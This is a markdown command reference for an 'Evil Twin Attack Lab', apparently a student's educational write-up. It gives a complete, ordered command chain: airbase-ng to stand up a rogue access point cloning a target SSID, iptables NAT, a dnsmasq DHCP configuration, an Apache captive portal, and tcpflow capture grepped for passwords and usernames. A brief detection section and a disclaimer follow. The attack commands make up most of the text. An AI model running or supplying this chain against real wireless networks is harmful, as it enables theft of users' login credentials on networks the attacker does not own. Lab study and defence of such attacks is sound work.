# Commands Reference - Evil Twin Attack Lab

This document contains all commands used during the Wireless Security Assessment lab.

**⚠️ DISCLAIMER:** All commands are for educational purposes only in authorized lab environments.

---

## Phase 1: Wireless Reconnaissance

### Enable Monitor Mode
```bash
# Stop conflicting processes
airmon-ng check kill

# Enable monitor mode on wireless interface
airmon-ng start wlan0

# Verify monitor mode is active
iwconfig wlan0mon
```

**Expected Output:**
```
wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.437 GHz  Tx-Power=20 dBm
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on
```

---

## Phase 2: Rogue Access Point Creation

### Start Fake AP
```bash
# Create rogue AP mimicking target SSID on channel 6
airbase-ng -c 6 --essid "wifi-mobile" wlan0mon
```

**Expected Output:**
```
08:47:56  Created tap interface at0
08:47:56  Trying to set MTU on at0 to 1500
08:47:56  Access Point with BSSID 02:00:00:00:00:00 started.
```

---

## Phase 3: Network Interface Configuration

### Configure Tap Interface
```bash
# Switch to root user
sudo su

# Assign IP address to tap interface
ifconfig at0 192.168.1.1 netmask 255.255.255.0

# Bring interface up
ifconfig at0 up

# Verify configuration
ifconfig
```

### Add Default Route
```bash
# Add route for the new network
route add -net 192.168.1.0 netmask 255.255.255.0 gw 192.168.1.1
```

---

## Phase 4: NAT and Firewall Configuration

### Configure iptables for NAT
```bash
# Flush existing rules
iptables -F
iptables -t nat -F

# Allow forwarding from rogue AP to internet
iptables -A FORWARD -i at0 -o eth0 -j ACCEPT

# Enable NAT (MASQUERADE)
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE

# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Verify rules
iptables -L -v -n
iptables -t nat -L -v -n
```

---

## Phase 5: DHCP/DNS Server Setup

### Create dnsmasq Configuration
```bash
# Create config file
cat > /etc/dnsmasq.conf << EOF
interface=at0
dhcp-range=192.168.1.2,192.168.1.30,255.255.255.0,12h
dhcp-option=3,192.168.1.1
dhcp-option=6,8.8.8.8,8.8.4.4
log-queries
log-dhcp
EOF
```

### Start dnsmasq
```bash
# Start dnsmasq with config and debug mode
dnsmasq -C /etc/dnsmasq.conf -d
```

**Expected Output:**
```
dnsmasq: started, version 2.90 cachesize 150
dnsmasq: reading /etc/resolv.conf
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: read /etc/hosts - 9 names
```

---

## Phase 6: Web Server (Captive Portal)

### Configure /etc/hosts
```bash
# Edit hosts file to redirect domain
echo "192.168.1.1 WiFiChallengeLab" >> /etc/hosts

# Verify
cat /etc/hosts
```

### Start Apache2 Server
```bash
# Start the web server
service apache2 start

# Navigate to web root
cd /var/www/html/

# List files
ls
```

---

## Phase 7: Credential Capture

### Monitor HTTP Traffic
```bash
# Capture HTTP traffic and filter for passwords
tcpflow -i any -g port 80 | grep "password"
```

### Alternative: Save All HTTP Traffic
```bash
# Capture all port 80 traffic to file
tcpflow -i any -g port 80 -w /tmp/http_capture.log

# Search for credentials in captured data
grep -i "password\|username\|user\|pass" /tmp/http_capture.log
```

---

## Cleanup Commands

### Stop All Services
```bash
# Stop airbase-ng
killall airbase-ng

# Stop dnsmasq
killall dnsmasq

# Stop Apache2
service apache2 stop

# Disable monitor mode
airmon-ng stop wlan0mon

# Flush iptables
iptables -F
iptables -t nat -F

# Disable IP forwarding
echo 0 > /proc/sys/net/ipv4/ip_forward
```

---

## Verification Commands

### Check Network Status
```bash
# View all interfaces
ifconfig

# Check routing table
route -n

# View active connections
netstat -tunap

# Check listening services
ss -tlnp
```

### Check Wireless Networks
```bash
# Scan for nearby networks
airodump-ng wlan0mon

# Show wireless info
iw dev
```

---

## Defensive Detection Commands

### How to Detect Evil Twin Attacks
```bash
# Detect duplicate SSIDs
airodump-ng wlan0mon

# Check BSSID consistency
sudo arp-scan --interface=wlan0 --localnet

# Monitor unusual DHCP servers
sudo dhcping -s 192.168.1.1
```

---

## References

- **Aircrack-ng Documentation:** https://www.aircrack-ng.org/
- **Dnsmasq Manual:** https://thekelleys.org.uk/dnsmasq/doc.html
- **iptables Tutorial:** https://www.netfilter.org/documentation/

---

**Author:** Preeti Deepak Soni  
**Project:** Wireless Security Assessment - Evil Twin Attack Lab  
**For Educational Purposes Only**
